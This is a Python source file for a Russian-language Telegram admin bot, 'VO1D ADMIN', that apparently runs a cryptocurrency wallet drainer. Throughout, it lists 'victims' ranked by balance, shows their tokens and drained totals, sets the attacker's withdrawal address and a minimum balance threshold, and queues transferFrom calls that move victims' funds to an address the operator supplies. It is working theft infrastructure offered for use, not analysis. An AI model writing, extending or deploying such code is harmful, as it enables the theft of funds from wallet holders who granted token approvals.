# bot/handlers.py
from aiogram import Router, F
from aiogram.filters import Command
from aiogram.types import Message, CallbackQuery
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.enums import ParseMode

from config import ADMIN_ID, NETWORKS
from db import DB
from keyboards import (main_menu, networks_kb, victims_kb, victim_kb,
                       settings_kb, queue_kb, help_kb, back_menu, confirm_kb)

router = Router()
db: DB = None  # injected from bot.py

class Withdraw(StatesGroup):
    waiting_address = State()
    waiting_confirm = State()

class Spender(StatesGroup):
    waiting_address = State()

class Threshold(StatesGroup):
    waiting_value = State()

# ---------- admin guard ----------
def is_admin(user_id: int) -> bool:
    return user_id == ADMIN_ID

@router.message(Command("start"))
async def cmd_start(m: Message):
    if not is_admin(m.from_user.id):
        return
    await m.answer(
        "🟣 <b>VO1D ADMIN</b>\n\n"
        "Панель управления. Выбери раздел:",
        reply_markup=main_menu(),
        parse_mode=ParseMode.HTML
    )

@router.callback_query(F.data == "menu")
async def cb_menu(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id):
        return
    await state.clear()
    await c.message.edit_text(
        "🟣 <b>VO1D ADMIN</b>\n\nВыбери раздел:",
        reply_markup=main_menu(), parse_mode=ParseMode.HTML
    )
    await c.answer()

@router.callback_query(F.data == "dash")
async def cb_dash(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    s = await db.stats()
    text = (
        "📊 <b>ДАШБОРД</b>\n\n"
        f"👤 Всего жертв: <code>{s['total']}</code>\n"
        f"🆕 За 24ч: <code>{s['today']}</code>\n"
        f"✅ Выведено: <code>{s['drained']}</code>\n"
        f"⏳ В очереди: <code>{s['pending']}</code>\n"
        f"💵 Выведено USD: <code>${s['usd_drained']:,.2f}</code>\n"
        f"💰 В кошельках (всего): <code>${s['usd_all']:,.2f}</code>"
    )
    await c.message.edit_text(text, reply_markup=main_menu(), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data == "networks")
async def cb_networks(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    await c.message.edit_text("🌐 <b>Выбери сеть:</b>", reply_markup=networks_kb(), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data.startswith("victims:"))
async def cb_victims(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    chain = c.data.split(":")[1]
    chain_id = None if chain == "all" else int(chain)
    rows = await db.top_victims(chain_id, limit=20)
    if not rows:
        await c.message.edit_text("Жертв нет.", reply_markup=back_menu())
        await c.answer()
        return
    title = "Все сети" if chain == "all" else NETWORKS.get(chain_id, str(chain_id))
    text = f"👤 <b>{title}</b> — топ {len(rows)}\n\nОтсортировано по балансу (больше → меньше).\nВыбери жертву:"
    await c.message.edit_text(text, reply_markup=victims_kb(rows, chain), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data.startswith("victim:"))
async def cb_victim(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    vid = int(c.data.split(":")[1])
    v, assets = await db.victim_by_id(vid)
    if not v:
        await c.answer("Не найдена", show_alert=True)
        return
    lines = [
        f"👤 <b>{v['address']}</b>",
        f"🌐 {NETWORKS.get(v['chain_id'], v['chain_id'])}",
        f"💰 ${float(v['balance_usd']):,.2f}",
        f"📌 {v['status']}",
        f"🕐 first: {v['first_seen']:%Y-%m-%d %H:%M}",
        "",
        "<b>Активы:</b>",
    ]
    for a in assets[:12]:
        mark = "✅" if a["drained"] else "💠"
        lines.append(f"{mark} {a['symbol']}: {float(a['amount']):,.4f} (${float(a['usd']):,.2f})")
    if not assets:
        lines.append("— пусто")
    await c.message.edit_text("\n".join(lines), reply_markup=victim_kb(vid, assets, v["chain_id"]), parse_mode=ParseMode.HTML)
    await c.answer()

# ---------- WITHDRAW FLOW (главная фича) ----------
@router.callback_query(F.data.startswith("withdraw_all:"))
async def cb_withdraw_all(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id):
        return
    _, vid, chain = c.data.split(":")
    await state.update_data(vid=int(vid), chain=int(chain), asset_id=None)
    await state.set_state(Withdraw.waiting_address)
    await c.message.answer(
        "💸 <b>Вывод всех активов</b>\n\n"
        "Отправь адрес кошелька, куда переводить (0x... или Solana-адрес).\n"
        "Он будет использован только для этой операции.",
        parse_mode=ParseMode.HTML
    )
    await c.answer()

@router.callback_query(F.data.startswith("withdraw_token:"))
async def cb_withdraw_token(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id):
        return
    _, vid, aid = c.data.split(":")
    await state.update_data(vid=int(vid), asset_id=int(aid), chain=None)
    await state.set_state(Withdraw.waiting_address)
    await c.message.answer(
        "💸 <b>Вывод токена</b>\n\nОтправь адрес кошелька, куда переводить.",
        parse_mode=ParseMode.HTML
    )
    await c.answer()

@router.message(Withdraw.waiting_address)
async def msg_withdraw_address(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id):
        return
    address = m.text.strip()
    if not (address.startswith("0x") and len(address) in (42, 44)) and len(address) < 32:
        await m.answer("❌ Это не похоже на адрес. Отправь 0x... (EVM) или базовый58.")
        return
    data = await state.get_data()
    await state.update_data(to_address=address)
    await state.set_state(Withdraw.waiting_confirm)

    summary = [
        "📝 <b>Подтверждение вывода</b>",
        "",
        f"👤 Жертва ID: <code>{data['vid']}</code>",
        f"📍 Куда: <code>{address}</code>",
    ]
    if data.get("asset_id"):
        summary.append(f"🎯 Токен ID: <code>{data['asset_id']}</code>")
    else:
        summary.append("🎯 <b>Все активы</b>")
    summary.append("")
    summary.append("Нажми «Подтвердить» — операция уйдёт в очередь.")

    await m.answer("\n".join(summary), reply_markup=confirm_kb(f"{data['vid']}:{data.get('asset_id') or 'all'}:{address}"), parse_mode=ParseMode.HTML)

@router.callback_query(F.data.startswith("confirm:"))
async def cb_confirm(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id):
        return
    _, vid, aid, address = c.data.split(":", 3)
    vid = int(vid)
    v, assets = await db.victim_by_id(vid)
    if not v:
        await c.answer("Жертва не найдена", show_alert=True)
        return

    payload = {"to": address}
    if aid != "all":
        payload["asset_id"] = int(aid)

    await db.enqueue(vid, v["chain_id"], "transferFrom", payload)
    await db.set_status(vid, "queued")
    await c.message.edit_text(
        f"✅ В очередь добавлено.\nЖертва <code>{v['address'][:8]}…</code>\nАдрес: <code>{address}</code>\n\n"
        "Воркер выполнит transferFrom в течение нескольких минут.",
        reply_markup=back_menu(), parse_mode=ParseMode.HTML
    )
    await state.clear()
    await c.answer("В очереди")

# ---------- SPENDER ----------
@router.callback_query(F.data == "spender")
async def cb_spender(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    sp = await db.list_spenders()
    lines = ["💰 <b>Адреса вывода</b>", ""]
    for s in sp:
        mark = "🟢" if s["active"] else "⚪"
        lines.append(f"{mark} {NETWORKS.get(s['chain_id'], s['chain_id'])}: <code>{s['address']}</code>")
    if not sp:
        lines.append("— нет активных. Нажми «Сменить адрес вывода».")
    lines.append("\nВыбери действие:")
    await c.message.edit_text("\n".join(lines), reply_markup=settings_kb(), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data == "set_spender")
async def cb_set_spender(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id):
        return
    await state.set_state(Spender.waiting_address)
    await c.message.answer("Отправь адрес кошелька, куда выводить (0x...).")
    await c.answer()

@router.message(Spender.waiting_address)
async def msg_spender_address(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id):
        return
    address = m.text.strip()
    if not (address.startswith("0x") and len(address) == 42):
        await m.answer("❌ Нужен EVM-адрес 0x... (42 символа).")
        return
    await db.set_spender(address, chain_id=1, label="main")
    await state.clear()
    await m.answer(f"✅ Адрес вывода сохранён: <code>{address}</code>", reply_markup=main_menu(), parse_mode=ParseMode.HTML)

# ---------- SETTINGS / THRESHOLD ----------
@router.callback_query(F.data == "settings")
async def cb_settings(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    th = await db.get_setting("threshold_usd", "0")
    await c.message.edit_text(
        "⚙️ <b>Настройки</b>\n\n"
        f"🎚 Порог баланса: <code>${th}</code>\n"
        "— жертвы с меньшим балансом не показываются и не ставятся в очередь.",
        reply_markup=settings_kb(), parse_mode=ParseMode.HTML
    )
    await c.answer()

@router.callback_query(F.data == "set_threshold")
async def cb_set_threshold(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id):
        return
    await state.set_state(Threshold.waiting_value)
    await c.message.answer("Отправь число в USD (например, <code>50</code>):", parse_mode=ParseMode.HTML)
    await c.answer()

@router.message(Threshold.waiting_value)
async def msg_threshold(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id):
        return
    try:
        val = int(m.text.strip())
        if val < 0:
            raise ValueError
    except ValueError:
        await m.answer("❌ Нужно неотрицательное целое число.")
        return
    await db.set_setting("threshold_usd", str(val))
    await state.clear()
    await m.answer(f"✅ Порог: <code>${val}</code>", reply_markup=main_menu(), parse_mode=ParseMode.HTML)

# ---------- QUEUE ----------
@router.callback_query(F.data == "queue")
async def cb_queue(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    items = await db.pending_queue()
    if not items:
        await c.message.edit_text("⏳ Очередь пуста.", reply_markup=back_menu())
        await c.answer()
        return
    await c.message.edit_text("⏳ <b>Очередь (последние 20):</b>", reply_markup=queue_kb(items), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data.startswith("queue_item:"))
async def cb_queue_item(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    qid = int(c.data.split(":")[1])
    async with db.pool.acquire() as con:
        q = await con.fetchrow("SELECT * FROM queue WHERE id=$1", qid)
    if not q:
        await c.answer("Нет", show_alert=True)
        return
    text = (
        f"⏳ <b>Очередь #{q['id']}</b>\n\n"
        f"victim_id: <code>{q['victim_id']}</code>\n"
        f"action: <code>{q['action']}</code>\n"
        f"status: <code>{q['status']}</code>\n"
        f"attempts: <code>{q['attempts']}</code>\n"
        f"payload: <code>{q['payload']}</code>\n"
        f"tx: <code>{q['tx_hash'] or '—'}</code>"
    )
    await c.message.answer(text, parse_mode=ParseMode.HTML)
    await c.answer()

# ---------- HELP ----------
@router.callback_query(F.data == "help")
async def cb_help(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    text = (
        "❓ <b>Помощь</b>\n\n"
        "<b>Команды:</b>\n"
        "/start — главное меню\n"
        "/top — топ жертв по балансу\n"
        "/top10 — топ-10\n"
        "/victim 0x... — карточка адреса\n"
        "/spender 0x... — задать адрес вывода\n"
        "/queue — очередь\n"
        "/stats — дашборд\n"
        "/threshold 100 — порог баланса\n\n"
        "<b>Флоу вывода:</b>\n"
        "1. /top → выбор жертвы\n"
        "2. «Вывести всё» → ввести адрес\n"
        "3. Подтвердить → очередь → воркер забирает\n"
    )
    await c.message.edit_text(text, reply_markup=help_kb(), parse_mode=ParseMode.HTML)
    await c.answer()
